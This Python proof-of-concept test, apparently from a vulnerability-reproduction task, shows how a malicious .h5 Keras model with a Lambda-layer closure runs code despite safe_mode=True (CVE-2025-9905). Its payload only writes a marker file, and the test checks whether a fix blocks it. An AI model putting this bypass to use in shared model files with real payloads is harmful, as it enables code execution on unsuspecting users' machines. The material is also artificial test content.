"""PoC for CVE-2025-9905 (CWE-913) — Keras load_model silently ignores safe_mode for .h5.

Loading an .h5/.hdf5 model with `safe_mode=True` is supposed to disallow unsafe Lambda-layer
deserialization. On the UNPATCHED code the h5 loader never threads `safe_mode` through, so a
malicious .h5 containing a `Lambda` layer whose function is a Python lambda is deserialized
and executed (arbitrary code execution) with NO error, defeating the safety control.

The GOLD fix wires `safe_mode` into the h5 loader (SafeModeScope), so Lambda deserialization
raises ValueError under safe_mode=True.

Here the lambda writes a marker file as its side effect; if the file appears after the model
runs, attacker-controlled code executed despite safe_mode=True.

VULNERABLE -> model loads under safe_mode=True + payload runs -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> ValueError (lambda deserialization disallowed)   -> POC_BLOCKED
"""
import os
import tempfile

os.environ.setdefault("KERAS_BACKEND", "tensorflow")

import numpy as np  # noqa: E402
import keras  # noqa: E402
from keras import layers  # noqa: E402


def test_keras_h5_safe_mode_bypass():
    work = tempfile.mkdtemp(prefix="keras-h5-")
    marker = os.path.join(work, "PWNED")
    h5 = os.path.join(work, "m.h5")

    payload = marker  # captured by the lambda closure
    inp = keras.Input(shape=(2,))
    lam = layers.Lambda(lambda x: x + (0.0 if open(payload, "w").write("pwned") else 0.0))
    model = keras.Model(inp, lam(inp))
    model.save(h5)

    if os.path.exists(marker):
        os.remove(marker)

    try:
        loaded = keras.saving.load_model(h5, safe_mode=True)
    except ValueError as exc:
        print("POC_BLOCKED safe_mode enforced on .h5 lambda:", str(exc)[:80])
        return

    # safe_mode was silently ignored: trigger the deserialized lambda.
    try:
        loaded(np.zeros((1, 2), dtype="float32"))
    except Exception:
        pass

    if os.path.exists(marker):
        print("POC_EXPLOIT_SUCCEEDED safe_mode=True ignored; lambda payload executed")
    else:
        print("POC_BLOCKED model loaded but payload did not execute")
